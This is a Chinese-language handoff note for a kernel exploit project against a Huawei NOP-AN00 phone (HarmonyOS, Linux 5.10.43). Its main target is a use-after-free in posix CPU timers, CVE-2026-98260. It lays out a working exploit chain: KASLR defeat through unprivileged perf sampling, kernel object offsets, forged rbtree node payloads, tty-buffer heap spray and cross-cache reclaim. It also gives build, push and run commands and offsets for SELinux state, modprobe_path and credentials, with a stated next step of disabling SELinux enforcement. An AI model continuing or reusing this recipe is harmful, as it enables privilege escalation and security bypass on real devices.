# 接手文档 —— NOP-AN00 (HarmonyOS 3.0.0 / Linux 5.10.43) 内核漏洞研究

> 写给下一个 session。目标只有一个：**把 CVE-2026-98260 的写原语在真机上打通**。
> 其余四个 CVE 的结论都已封闭（第 4、6、7 节），不要重走。

---

## 0. 一句话现状

98260 的**触发、原语代数、对象几何、回收介质、跨 cache 接管全部已验证**，
唯一没做到的是**最后一击没中**：oracle 判据（`boot_id` 前 8 字节归零）始终不触发。
剩下的是 3 个可以用单次实验排除的怀疑点，全部写在 **5.8**。

---

## 1. 环境与设备事实

| 项 | 值 |
|---|---|
| 设备 | Huawei `NOP-AN00`，Kirin 9000，`hisilicon,baltimore` |
| 系统 | HarmonyOS 3.0.0，`Linux 5.10.43 #1 SMP PREEMPT` |
| 架构参数 | arm64，VA_BITS=39，KERNEL_TEXT_BASE `0xffffffc010000000`，4 KiB 页，8 核 |
| 当前权限 | `uid=2000(shell)`，SELinux **enforcing** |
| adb | 设备 `39R0221511004817`，`adb shell` 直连 |
| **本 boot 的 slide** | **`0x2738880000`**（text = `0xffffffe748880000`） |
| 本 boot 的 boot_id | `415a9c82-1bf9-424a-9aaf-b0d5b50c54eb` |
| 系统负载 | 常驻 load ≈ 45（用户 App 占满），`free -m` 约 470 MB 可用 |

**重启后 slide 必变**，用第 3 节的方法重解。boot_id 变了也说明设备重启过。

---

## 2. 观测通道（这是本项目最重要的资产）

### 2.1 可用的

| 通道 | 用途 | 备注 |
|---|---|---|
| **`perf_event_paranoid = -1`** | 无特权 `PERF_COUNT_SW_CPU_CLOCK` + `PERF_SAMPLE_IP` 拿**未签名** `regs->pc`（PAC 只签栈上的 LR）→ **解 KASLR slide** | 工具 `_work/dev/perfips.c` + `_work/py/get_slide.py` |
| **`/proc/slabinfo` 对 uid 2000 可读** | **逐 cache 的 slab 级观测**，且是**活数据** | 见 2.2 |
| `/proc/sys/kernel/random/boot_id` | 非破坏写 oracle（0444） | 写 0 后打印成 `00000000-…` |
| `/sys/fs/selinux/enforce` | permissive 判据 | |

### 2.2 `/proc/slabinfo` 实测数据（本机）

```
posix_timers_cache  280B  29 objs/slab  2 pages/slab   ← order-1
kmalloc-256         256B  32 objs/slab  2 pages/slab   ← order-1
kmalloc-512         512B  32 objs/slab  4 pages/slab   ← order-2
kmalloc-1k         1024B  32 objs/slab  8 pages/slab   ← order-3
kmalloc-8k         8192B   4 objs/slab  8 pages/slab   ← order-3
skbuff_head_cache   320B  25 objs/slab  2 pages/slab
task_struct        3904B   8 objs/slab  8 pages/slab
```

活数据验证：拉起 150 个进程 → `task_struct` 6837→6971、`signal_cache` 1020→1110、
`sighand_cache` 816→960。`active_objs` 也是活的（13833→9377）。
**没有 `kmalloc-cg-*`**（`CONFIG_MEMCG_KMEM` 关闭）。

### 2.3 明确不可用（不要浪费时间）

- `dmesg` / `klogctl` → **EPERM**（华为删掉了 `dmesg_restrict` 检查，只留 `capable(CAP_SYSLOG/SYS_ADMIN)`）
- `/dev/kmsg` → 0600；`pstore` 已丢；`logcat -b kernel` 空
- tracefs：`set_event` / `current_tracer` / `events/*/enable` 全部 denied
- `CONFIG_KPROBES=n`
- `/proc/buddyinfo` → **Permission denied**
- `SYSVIPC` 未编译（`msgget` ENOSYS）；`add_key` EACCES；`io_uring` ENOSYS；`bpf` EPERM
- `mq_open` 在 bionic 里**没有符号**（链接失败）
- `kernel` 源码树里 `MSG_COPY` 之类路径都不可用

---

## 3. 解 KASLR slide（每次重启后必做）

```powershell
cd E:\Kirin9000-43499
# 1) 编译并推送连采 IP 的探针
& "_work\android-ndk-r27c\toolchains\llvm\prebuilt\windows-x86_64\bin\clang.exe" `
  --target=aarch64-linux-android29 -O2 -static -fPIE _work\dev\perfips.c `
  -o _work\dev\perfips -pthread
adb push _work\dev\perfips /data/local/tmp/perfips ; adb shell "chmod 755 /data/local/tmp/perfips"
# 2) 解 slide（脚本内部取众数、按 64 KiB 对齐）
python _work\py\get_slide.py
```

原理：`paranoid=-1` 允许无特权开 kernel-only 的 `PERF_COUNT_SW_CPU_CLOCK`，
`PERF_SAMPLE_IP` 采样到的 `regs->pc` 落在内核 text 区间，取模 64 KiB 即可定位。
`HW_BREAKPOINT` 不可用（内核地址断点要 `CAP_SYS_ADMIN`，见 `kernel/events/hw_breakpoint.c:423`；
`perf_event_open(PERF_TYPE_BREAKPOINT)` 各种变体都返回 EINVAL）。

---

## 4. 五个 CVE 的价值排序（已封闭的结论）

| CVE | 价值 | 结论 |
|---|---|---|
| **2026-98260** | **最高** | 原语干净且可达。缺的只是最后一击（见第 5 节） |
| 2026-43499 | 第二 | 理论可达，但链子 panic 在华为代码里，且**验证回路是瞎的**（无 dmesg/klog）。见第 7 节 |
| 2026-64560 | **0（已证不可达）** | `de_thread` 的 `notify_count` 硬性串行化，`-ESRCH` 分支在 exec 路径上不可达。见第 6 节 |
| 2026-43284 | 0 | 6.5 才引入，本机 5.10.43 不含 |
| 2026-46242 | 0 | 6.4 才引入，本机 5.10.43 不含 |

---

## 5. CVE-2026-98260 —— 完整技术状态（主战场）

### 5.1 触发

| 环节 | 状态 | 证据 |
|---|---|---|
| UAF 触发（k_itimer 释放后 timerqueue node 仍挂在 `sig->posix_cputimers`） | ✅ 稳定 | harness 日志 `round0: reaped, write fired`，多轮一致 |

harness：`work/timer-98260/src/timer98260.c` → 编译产物 `_work/dev/t98260`。

### 5.2 写原语代数（源码级核对过）

`cleanup_timerqueue()` → `timerqueue_del(head, node)` →
`rb_erase_cached(node, &head->rb_root)`：

```c
/* include/linux/rbtree.h:144 —— 本树没有 RB_CLEAR_NODE！ */
static inline void rb_erase_cached(struct rb_node *node, struct rb_root_cached *root)
{
	if (root->rb_leftmost == node)
		root->rb_leftmost = rb_next(node);
	rb_erase(node, &root->rb_root);
}
```

`rb_erase` → `__rb_erase_augmented`：当 `tmp = node->rb_left == NULL` 时

```c
pc = node->__rb_parent_color;  parent = __rb_parent(pc);
__rb_change_child(node, child = node->rb_right, parent, root);
/* parent==NULL ⇒ root->rb_node = child  ⇒  *(u64 *)head = rb_right */
```

⇒ **`pc=0 && rb_left=0` ⇒ `*(u64*)head = rb_right`**（head 就是 `ctmr->head`，即该节点的
`rb_root_cached` 基址，写偏移 0）。

对照：如果走 `rb_left != NULL` 分支，进入的是 successor 重排路径，
**不会**产生"写 root"的效果 —— 所以 payload 必须让 `rb_left = 0`。

### 5.3 对象几何（从 kernel Image 反汇编实测，不是猜的）

`struct k_itimer`（本树比主线 5.10 多 `t_hash`/`kclock`/`it_active`，`it_overrun*` 是 s64）：

| off | 字段 | | off | 字段 |
|---|---|---|---|---|
| 0x00 | `list` | | 0x48 | `it_overrun` |
| 0x10 | `t_hash` | | 0x50 | `it_overrun_last` |
| 0x20 | `it_lock`(4B) | | 0x58 | `it_requeue_pending` |
| 0x28 | `kclock` | | 0x5c | `it_sigev_notify` |
| 0x30 | `it_clock` | | 0x60 | `it_interval` |
| 0x38 | `it_id` | | 0x68 | `it_signal` |
| 0x40 | `it_active` | | 0x70 | `it_pid`/`it_process` |
| | | | 0x78 | `sigq` |
| | | | **0x80** | **`it.cpu.node`** |

`struct cpu_timer { timerqueue_node node; timerqueue_head *head; struct pid *pid; int firing; }`
⇒ 相对 node：`pc`@0x00、`rb_right`@0x08、`rb_left`@0x10、`expires`@0x18、**`head`@0x20**。

**Image 证据**（`python _work\py\disas.py <sym> <n>`）：

- `posix_cpu_timer_create`：`ldr w10, [x0, #0x30]` = `it_clock` ⇒ 布局表成立
- `posix_cpu_timer_set`：`ldr x8, [x0, #0xa0]` = `ctmr->head` ⇒ node=0x80
- `posix_cpu_timer_set`：`ldr x23, [x20, #0x98]` = `node.expires` ⇒ node=0x80

> 历史坑：harness 里曾写 `TIMER_NODE_OFF 0x78`，**错 8 字节**，导致所有 payload 网格错位。
> 已修为 `0x80`（commit `4b1da4a`）。

### 5.4 payload 规范（伪装 node 的 5 个字）

| 相对 node | 值 | 说明 |
|---|---|---|
| +0x00 `pc` | **0** | parent=NULL，红黑树着色合法 |
| +0x08 `rb_right` | **V**（oracle 用 0） | 被写进 `*(u64*)head` 的值 |
| +0x10 `rb_left` | **0** | 必须为 0 才走"写 root"分支 |
| +0x18 `expires` | **非 0**（用 1） | 为 0 则 `cpu_timer_dequeue()` 直接返回，erase 不发生 |
| +0x20 `head` | **T**（目标地址） | 以前漏写这个字段 |

判据 T：`boot_id` 绝对地址 = `KERN_TEXT + slide + 0x3eeac44`（可读回、非破坏）。
`boot_id` 是普通 `.data` 变量（不是 `.rodata`），内核可写。

### 5.5 介质搜索结果（全部实测，别重复）

| 介质 | 命中 cache | 内容可控 | 持久 | 判定 |
|---|---|---|---|---|
| 匿名页 fault | 无（MOVABLE，且 order-0） | — | — | ❌ 永不接 slab 页 |
| `AF_UNIX` `send()` 小报文 | 只涨 `skbuff_head_cache` | 载荷不进 kmalloc | ✅ | ❌ 载荷走 page_frag |
| `AF_UNIX` `send()` 7872B | `kmalloc-8k` = **order-3**（不是 order-1） | ✅ | ✅ | ❌ 与 order-1 页不匹配 |
| `perf_event_open` | `kmalloc-1k`(+818/800次) | 仅 attr | ✅ | 备选 |
| `pipe` + write | `kmalloc-192` | ✅ | ✅ | 档位不对 |
| `fsetxattr` 200B | 1k/2k/192 | ✅ | ❌ 瞬时 | ❌ |
| **`/dev/ptmx` + write** | **`kmalloc-512`**（13627→15000 / 800次） | ✅ **就是写入的字节** | ✅ 不读就挂着 | ✅ **已选用** |

`ptmx` 细节：`tty_buffer_alloc` → `kmalloc(0x18 + size)`，size∈[180,480] **恒落 kmalloc-512**；
我们的数据从对象 `+0x18` 开始。pty 系统级上限 **4095**（`+0 objects (total 4095)` 即已满）。

> 5.10 的 `page_frag` 是**固定 order-3**（`mm/page_alloc.c:5307`，`PAGE_FRAG_CACHE_MAX_ORDER`），
> 而不是 `min(get_order(size), MAX)`（那是 ≥6.11）。公开 PoC 的 8192B AF_UNIX frag 在 5.10 上不可用。

### 5.6 SLUB 侧事实与 drain 时序（都量过）

| 事实 | 数据 |
|---|---|
| `posix_timers_cache` 双向可驱动 | `timer_create(SIGEV_NONE)` → `kmem_cache_zalloc`（`posix-timers.c:458`） |
| 灌满 | 12000 个 timer → slabdata 77 → **472** |
| 空 slab **确实回 buddy** | `timer_delete` 后 **10ms** → slabdata 回 **77**（392 个 slab 全归还） |
| 释放是 **RCU 延迟** | `release_posix_timer()` 走 `call_rcu`；立即读 slabinfo 仍是 472 |
| 跨 cache 接管成立 | 回收后在 CPU5 喷 4095×440B ptmx → `kmalloc-512` slabdata **529→874（+345 slab = 690 页）** |

**drain 必须轮询**（已实现 `wait_drain()`）。日志证据：

```
slab[zombie]       slabs=536
slab[after-drain]  slabs=506
drain-wait: 10ms   posix_slabs=100
```

（在此之前是 0.7s 后才回落，喷洒全喷在别的页上。）

其他 SLUB 相关：
- `SLAB_FREELIST_RANDOM=y`，hardened=n
- slab 页是 UNMOVABLE，匿名 fault 请求 MOVABLE ⇒ 匿名页永远抢不到 freed slab 页
- SLUB 不会丢弃 CPU 的 **active slab**，所以 harness 里有 **pushers（29 个）** 把 active slab 挤走，
  以及 `refill_free_on_cpu5()` 越过 `min_partial`
- CPU5 是 victim 的分配 CPU（exec thread 绑在 CPU5）

### 5.7 已经实现/改动的代码（`work/timer-98260/src/timer98260.c`）

常量：`TIMER_OBJS_PER_SLAB 29`、`TIMER_STRIDE 0x118`、**`TIMER_NODE_OFF 0x80`**、
`CPU_TIMER_HEAD_REL 0x20`、`VMA_COUNT 40000`、`LOCKERS 2`、`SPRAY_PAGES 6144`、
`PREFILL_MAX 14000`、`CHURN 1024`。

新增：

- `slab_slabs(name)` —— 读 `/proc/slabinfo` 取某 cache 的 `slabdata`
- `wait_drain(max_slabs, ms_max)` —— 轮询到回落（当前调用 `wait_drain(100, 2000)`）
- `PTMX_HDR 0x18` / `PTMX_OBJ 512` / `PTMX_LEN 480`
- `build_payload512()` —— 按 `mod 512` 铺 29 个槽位的 residue 网格（见 5.8-c）
- `ptmx_spray(target, n)` —— 开 pty + write，最多 7000 fd（实际被系统上限卡在 4095）
- `skb_spray()` 开头：`if (getenv("PTMX")) return ptmx_spray(target, 4000);`

### 5.8 剩余三个怀疑点（按可能性排序，每个一次实验）

**(a) drain 阈值太松。** 当前 `wait_drain(100, 2000)` 停在 100，而基线是 **77** ——
victim 那页可能仍在剩下的 23 个 slab 里。

```c
wait_drain(100, 2000)   →   wait_drain(80, 3000)
```

**(b) pty 上限被前面的运行吃满。** 日志第一行就是 `ptmx spray: +0 objects (total 4095)`，
说明 4095 是系统级上限且**已被占满**。

> `/proc/sys/kernel/pty/nr` 与 `/proc/sys/kernel/pty/max` **Permission denied**（实测），
> 所以上限只能从喷洒返回值反推：4095。

排查思路：`g_ptmx_fds[]` 目前从不 `close()`（进程退出才释放）。确认 t98260 每轮都干净退出；
若同一进程内多轮调用 `ptmx_spray()`，第一轮就吃满 4095，后续轮次一个对象都喷不进。
必要时在拨喷前先释放上一轮 fd，或把喷洒放在**独立子进程**里（用完即退出，fd 自动回收）。

**(c) 480 字节窗口覆盖不全。** `PTMX_LEN=480` → 覆盖对象 [0x18, 0x1f8) = [24,504)，
漏掉 [0,24) 和 [504,512)。29 个槽位的 residue `r_k = (280k + 0x80) mod 512`：

```
k :  0   1   2   3   4   5   6   7   8   9  10  11  12  13  14
r :128 408 176 456 224 504 272  40 320  88 368 136 416 184 464
k : 15  16  17  18  19  20  21  22  23  24  25  26  27  28
r :232   0 280  48 328  96 376 144 424 192 472 240   8 288
```

- `r < 24`：**k=16 (r=0)、k=27 (r=8)** → 节点落在 tty_buffer 头里，不可控
- `r ≥ 504-0x28`：**k=5 (r=504)** 完全溢出；**k=14 (r=464)、k=25 (r=472)** 尾字溢出

⇒ 当前覆盖 24/29 ≈ 83%。把 `PTMX_LEN` 从 480 提到 **488**（对象正好 512，
覆盖 [24,512)）即可把 k=5/14/25 救回来，丢失降到 2/29 = 6.9%。

**(d) 若以上都排除**：怀疑 `expires`（=1）在 victim 被 tick 处理前没被消费 ——
需要主动推进 CPU 时间（busy loop），或确认 tick 落在 victim 的 CPU。

### 5.9 已知安全失败模式（不会崩机）

| 情况 | 后果 |
|---|---|
| 喷洒未命中 victim 页 | node 保留原值（`pc=1`、子为 NULL、`head` 是真 tqhead）→ 擦除写 tqhead 自己 → 无害 |
| 命中但 `expires` 被写成 0 | `cpu_timer_dequeue()` 直接返回 → node 留队列 → 组退出时用真 head 擦除 → 无害 |
| 命中且五字齐全 | `*(u64*)boot_id = 0` → 可读回，非破坏 |

危险只出现在"`pc=0` 且 `head` 是非内核地址"的情况 —— oracle 用 `boot_id` 不会触发。

### 5.10 复现命令

```sh
# 设备侧
cd /data/local/tmp
PTMX=1 ./t98260 --slide 0x2738880000 --target bootid \
    --prefill 14000 --refill 116 --pushers 29
cat /proc/sys/kernel/random/boot_id      # 成功 = 00000000-0000-...
```

CLI：`--slide/--rounds/--prefill/--spray/--rcu/--refill/--pushers/--stages/
--stage-ms/--skb-socks/--skb-per/--skb-only/--demo-reuse/--reuse-n/--reuse-ms/
--poison/--gdelay/--vmavec/--value/--dry/--norefill`，
`--target` 支持 `bootid|panic|kptr|enforcing|addr:0x…|node:cred`。
环境变量 **`PTMX=1`** 切到 ptmx 介质；`--poison` 让非网格位置填非规范指针（fault 判据）。

---

## 6. CVE-2026-64560 —— 已证不可达（不要重开）

**结构性结论**：`fs/exec.c` 的 `de_thread()` 顺序是硬约束

```
:1065  zap_other_threads(tsk)                  → SIGKILL 发给 A
:1069  while (sig->notify_count) schedule();    ← 必须等 A 真正退出（__exit_signal 递减）
:1143  exchange_tids / release_task(leader)     ← 到这步 leader 的 sighand 才 = NULL
```

⇒ **A 的 disarm 必然早于 leader 的 `sighand=NULL`**，而
`posix_cpu_timers.c:604`（`posix_cpu_timer_set`）与 `:431`（`posix_cpu_timer_del`）
的 `sighand == NULL → -ESRCH` 分支要求相反顺序。280+ 轮零命中是结构原因，不是调参。

补充实测：leader 自己 `sys_exit` **不会** NULL 掉 sighand —— `exit.c:670` 的
`thread_group_leader` 分支下 `autoreap = thread_group_empty() && …`，
组里还有线程 ⇒ 不 `release_task` ⇒ `__exit_signal` 不跑（`src/leaktest.c` 验证：
`esrch=0`）。

`posix-cpu-timers.c:437` 的 `WARN_ON_ONCE(ctmr->head || timerqueue_node_queued(...))`
说明"被 reap 的 task 上还挂着 queued node"可达，但可达的是**堆上的 k_itimer**
（`timer_create`+`timer_settime`）：非 leader exec 换掉老 leader 后，任何线程再对该 timer
做 `settime/delete` → `-ESRCH` → node 不去队。后果是 **timer 对象泄漏 + 悬挂队列项，
对象不释放 ⇒ 无 UAF ⇒ 无写原语**。

**另外**：`cpu_timer_fire()` 第一分支 `it_sigev_notify == 0 == SIGEV_NONE`（`do_cpu_nanosleep`
的栈上 timer 恒为此）⇒ 泄漏 node 被 tick 处理时**只把 expires 清零**，天然零观测。
所以"等它崩"这条判据对 64560 不成立。

保留可复用的测量（对任何走 timerqueue 的路径都有用）：

- `struct k_itimer`: `it.cpu.node` = **0x80**
- `do_cpu_nanosleep` 栈上 node 绝对位置：`el0_svc_common` 0x30 +
  `__arm64_sys_clock_nanosleep` 0x50 + `do_cpu_nanosleep` 0x1c0（`timer` 在 `sp+0x38`）
  ⇒ **node = T-0x188**
- `core_sys_select`：`stack_fds @ sp+0x60`（绝对 T-0x230，只写前 `6*s` 字节，**够不到** T-0x188）
- `vfs_writev`：`iovstack @ sp+0x38`（绝对 T-0x158，差 0x30）
- **`__arm64_sys_vmsplice`：`iovstack @ sp+0x70`（绝对 T-0x1a0）→ 与 node 五字段严丝合缝**：
  `pc`=iov[1].len、`rb_right`=iov[2].base、`rb_left`=iov[2].len、
  `expires`=iov[3].base、`head`=iov[3].len
- `rb_erase_cached` 无 `RB_CLEAR_NODE` ⇒ `pc` 原样进 `rb_erase`

---

## 7. CVE-2026-43499（GhostLock）—— 第二顺位

- 5.10 受影响，链子会在**华为自有代码**里 panic
- 阻塞点是**验证回路盲**：无 dmesg/klog/tracefs/pstore，每次失败只能看到"设备重启了"
- 现在多了一条 `/proc/slabinfo` 可用于 slab 层面判断，但看不到内核栈/指令流，救不了
- 若要重开：优先找"不 panic 的中间可观测点"（例如用 slabinfo 观察某个 cache 的变化来间接确认走到哪一步）

---

## 8. 工具与产物清单

### 8.1 源码（`work/timer-98260/src/`）

| 文件 | 作用 |
|---|---|
| `timer98260.c` | **主 harness**（1368+ 行）：触发器 + drain + 喷洒 + oracle |
| `targets.h` | 内核静态偏移表（见 8.3） |
| `payload_model.py` / `msg256_safety.py` | 29 槽位 × 半页的代数重放、安全槽位分析 |
| **`t64560stk.c`** | 64560 栈变体原型（含 `vmsplice` 盖章、spinner 拥塞、`FAULT=1` 用户页判据） |
| `leaktest.c` | 64560 泄漏路径最小验证（证明 leader `sys_exit` 不 NULL sighand） |
| `slabdrv.c` | 双向驱动 `posix_timers_cache` |
| `slabdiff.c` | **全表 slabinfo diff** —— 回答"某 syscall 落哪个 cache" |
| `reclaim.c` / `reclaim2.c` | 灌满→RCU 等页回→喷→观测 |
| **`reclaim3.c`** | 上述 + ptmx 喷洒 + CPU5 绑核（**跨 cache 接管的参考实现**） |
| `media.c` | 介质落点探针（`perf/ptmx/pipe/xattr`） |
| `skbprobe.c` | 证明 skb 载荷不进 kmalloc 任何一档 |

### 8.2 二进制（`_work/dev/`）

`t98260`、`t64560stk`、`leaktest`、`slabdrv`、`slabdiff`、`reclaim`、`reclaim2`、
`reclaim3`、`media`、`skbprobe`、`perfips`、`disas.py` 相关脚本

### 8.3 关键偏移（`work/timer-98260/src/targets.h`）

```
KERN_TEXT          0xffffffc010000000
OFF_SYSCTL_BOOTID  0x3eeac44      u8 bootid[16]  (0444 可读，oracle)
OFF_PANIC_ON_OOPS  0x36fd318
OFF_KPTR_RESTRICT  0x36e3bc8
OFF_SELINUX_STATE  0x3ebb068
OFF_MODPROBE_PATH  0x36d0388
OFF_INIT_USER_NS   0x3703510
OFF_INIT_GROUPS    0x3704978
OFF_ROOT_USER      0x3703728
cred: caps +0x30/0x38/0x40, security +0x78
task: real_cred 0x800, cred 0x808, comm 0x810, posix_cputimers 0x7a0,
      rb_leftmost 0x7b0/0x7c8/0x7e0, signal 0x7b0
```

### 8.4 编译与推送（照抄）

```powershell
cd E:\Kirin9000-43499
$clang = "_work\android-ndk-r27c\toolchains\llvm\prebuilt\windows-x86_64\bin\clang.exe"
& $clang --target=aarch64-linux-android29 -O2 -g0 -w -static -fPIE `
         -I work\timer-98260\src work\timer-98260\src\timer98260.c `
         -o _work\dev\t98260 -pthread
adb push _work\dev\t98260 /data/local/tmp/t98260
adb shell "chmod 755 /data/local/tmp/t98260"
```

反汇编内核符号：

```powershell
python _work\py\disas.py <symbol> <n_insns>     # 用 kernel_Image + kallsyms.json
```

### 8.5 内核源码与镜像位置

```
NOP-AN00-AN00P-AN01P_HarmonyOS3_0_0_opensource_tar\Code_Opensource\kernel\   ← 完整源码树
  kernel/time/posix-timers.c / posix-cpu-timers.c / fs/exec.c / kernel/exit.c
  include/linux/posix-timers.h / include/linux/rbtree.h / lib/rbtree.c
BASE整理\boot_unpacked\BOOT\kernel_Image                                    ← 裸 Image（反汇编用）
_work\out\kallsyms.json                                                     ← 符号表
```

---

## 9. 设备操作纪律（踩过的坑）

1. **永远不要 `pkill -f t98260`** —— 会匹配到自己的 shell。用 `kill -9 <具体 pid>`。
2. 重启后：等 ~30s → `free -m` 确认 ≥ ~1G → 重新 `chmod`（`/data/local/tmp` 下文件保留但权限可能丢）。
3. **slide 必须重解**（第 3 节），旧 slide 会让所有地址错位，表现为"什么都打不中"。
4. `/tmp` 在这台机器上**不存在**，日志写 `/data/local/tmp/`。
5. PowerShell 会吞内联的 `$()`、`|`、括号和嵌套引号 —— **复杂 shell 一律写成 `.sh` 文件再 `adb shell 'sh /data/local/tmp/x.sh'`**。
6. 会挂死的进程（例如写错的自旋）要用 `timeout N` 包住。
7. 设备常态：load ≈ 45、`free -m` ≈ 470 MB，不是我们的负载，别误判。

---

## 10. 提交与文档索引

### commits

```
e53024b  98260: async RCU drain detected, add slabinfo poll before spray
4b1da4a  98260: node offset 0x80 (Image-verified), ptmx/kmalloc-512 medium wired, payload writes head@node+0x20
d823e8a  98260: media hunt done - ptmx tty_buffer hits kmalloc-512
7779cb7  98260: slabinfo is live for uid2000; posix slabs return to buddy in 10ms
eae4c24  98260: skb spray does not touch any kmalloc cache (measured)
6827189  64560: proof the leak is unreachable via de_thread serialization
5162d55  64560: real stamp geometry (node T-0x188), vmsplice vehicle
1fd83e6  64560: race direction fix (late A wake), silent-leak proof, fault-probe detector
8d615bd  64560: boot_id write-oracle runner
```

### 文档（`work/`）

| 文件 | 内容 |
|---|---|
| **`HANDOFF-98260.md`** | 本文件 |
| `cve-2026-98260-supply-reversed.md` | slabinfo 可用性、页回 buddy、skb 不进 kmalloc（第 6 节修正） |
| `cve-2026-98260-medium-ptmx.md` | 介质对比、ptmx 偏移数学、集成规格 |
| `cve-2026-64560-notes-8-leak-observability.md` | 泄漏路径源码逐行确认 |
| `cve-2026-64560-notes-9-stamp-geometry.md` | 全部实测栈帧偏移 |
| `cve-2026-64560-notes-10-unreachable.md` | 不可达证明 |
| `cve-2026-64560-impl-spec.md` / `prototype-status.md` | 64560 早期设计与原型状态 |
| `cve-value-assessment-nop-an00.md` | 五 CVE 价值评级（已被第 4 节取代） |

---

## 11. 下一步就做这三件事（按顺序）

1. `wait_drain(100, 2000)` → **`wait_drain(80, 3000)`**
2. `PTMX_LEN` 480 → **488**（覆盖 [24,512)，救回 k=5/14/25 三个槽位）
3. 查 `/proc/sys/kernel/pty/nr`，确认 pty 没被吃满；必要时在 `ptmx_spray()` 里
   先释放上一轮的 fd

然后重跑：

```sh
PTMX=1 ./t98260 --slide <当前slide> --target bootid --prefill 14000 --refill 116 --pushers 29
```

成功 = `boot_id` 变 `00000000-0000-…`。打通后立刻换 `--target enforcing`
（`selinux_state` 两写配方：写 0 再写 1）做更有意义的 PoC。
